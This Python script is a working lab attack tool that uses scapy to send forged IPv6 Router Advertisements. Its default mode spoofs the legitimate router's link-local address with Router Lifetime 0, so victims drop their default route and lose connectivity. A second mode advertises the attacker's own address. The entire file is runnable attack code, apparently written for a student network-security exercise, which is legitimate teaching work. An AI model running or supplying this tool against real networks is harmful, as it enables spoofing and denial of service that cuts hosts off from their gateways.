#!/usr/bin/env python3
"""
Rogue IPv6 Router Advertisement -- lab attack tool.

Default mode ("spoof-legit") sends Router Advertisements that carry the
legitimate router's link-local address while being sent from the attacker's
own Ethernet address.  The Router Lifetime is 0, so the victim removes the
legitimate default route and loses connectivity to the server subnet.

A second mode ("own") advertises the attacker's own link-local address.
It is useful for comparing a straightforward rogue router with the
link-local spoofing variant.

Run this program with sudo (raw sockets are required).
"""

import argparse
import os
import subprocess
import sys
import time

try:
    from scapy.all import (
        Ether,
        ICMPv6NDOptSrcLLAddr,
        ICMPv6ND_RA,
        IPv6,
        get_if_hwaddr,
        sendp,
    )
except ImportError:
    sys.stderr.write("scapy is required (install python3-scapy)\n")
    sys.exit(1)

ATTACKER_IPV4 = "172.25.10.66"
LEGIT_LL = "fe80::a8bb:ccff:fe00:1"  # EUI-64 of aa:bb:cc:00:00:01
HOME_DIR = "/home/ubuntu"
RESULT_DIR = os.path.join(HOME_DIR, ".local", "result")
LOG_FILE = os.path.join(RESULT_DIR, "attack.log")


def find_interface():
    """Locate the victim-LAN interface by its IPv4 address."""
    out = subprocess.check_output(["ip", "-4", "-o", "addr", "show"], text=True)
    for line in out.splitlines():
        if ATTACKER_IPV4 + "/" in line:
            return line.split()[1].split("@")[0]
    raise SystemExit("could not find the attacker interface (expected %s)" % ATTACKER_IPV4)


def eui64(mac):
    """Compute the modified EUI-64 link-local address for a MAC address."""
    b = [int(x, 16) for x in mac.split(":")]
    eui = [b[0] ^ 0x02, b[1], b[2], 0xFF, 0xFE, b[3], b[4], b[5]]
    groups = ["%02x%02x" % (eui[i], eui[i + 1]) for i in range(0, 8, 2)]
    return "fe80::" + ":".join(g.lstrip("0") or "0" for g in groups)


def default_interval():
    """Read the per-student interval from attack_defaults.sh."""
    path = os.path.join(HOME_DIR, "attack_defaults.sh")
    try:
        with open(path) as fh:
            for line in fh:
                line = line.strip()
                if line.startswith("ATTACK_INTERVAL_MS="):
                    return int(line.split("=", 1)[1]) / 1000.0
    except (OSError, ValueError):
        pass
    return 0.5


def main():
    parser = argparse.ArgumentParser(description="Send forged IPv6 Router Advertisements")
    parser.add_argument(
        "--mode",
        choices=["spoof-legit", "own"],
        default="spoof-legit",
        help="spoof-legit: use the real router's link-local address (default); "
        "own: advertise the attacker's own link-local address",
    )
    parser.add_argument(
        "--interval",
        type=float,
        default=None,
        help="seconds between RAs (default: value from attack_defaults.sh)",
    )
    parser.add_argument(
        "--count",
        type=int,
        default=0,
        help="number of RAs to send (0 = run until interrupted)",
    )
    parser.add_argument(
        "--legit-ll",
        default=LEGIT_LL,
        help="link-local address to impersonate in spoof-legit mode",
    )
    args = parser.parse_args()

    if os.geteuid() != 0:
        raise SystemExit("run this program with sudo (raw sockets are required)")

    iface = find_interface()
    mac = get_if_hwaddr(iface)
    interval = args.interval if args.interval is not None else default_interval()

    if args.mode == "spoof-legit":
        src_ll = args.legit_ll
    else:
        src_ll = eui64(mac)

    os.makedirs(RESULT_DIR, exist_ok=True)

    packet = (
        Ether(src=mac, dst="33:33:00:00:00:01")
        / IPv6(src=src_ll, dst="ff02::1", hlim=255)
        / ICMPv6ND_RA(chlim=64, routerlifetime=0, prf=1)
        / ICMPv6NDOptSrcLLAddr(lladdr=mac)
    )

    print("[*] interface=%s mac=%s source_ll=%s interval=%.2fs"
          % (iface, mac, src_ll, interval))
    print("[*] sending Router Advertisements with Router Lifetime = 0")
    print("[*] press Ctrl-C to stop")

    sent = 0
    try:
        while args.count == 0 or sent < args.count:
            sendp(packet, iface=iface, verbose=False)
            sent += 1
            line = "%s sent RA #%d src=%s mac=%s lifetime=0" % (
                time.strftime("%Y-%m-%dT%H:%M:%S"),
                sent,
                src_ll,
                mac,
            )
            print(line, flush=True)
            with open(LOG_FILE, "a") as fh:
                fh.write(line + "\n")
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[*] stopped after %d Router Advertisements" % sent)


if __name__ == "__main__":
    main()
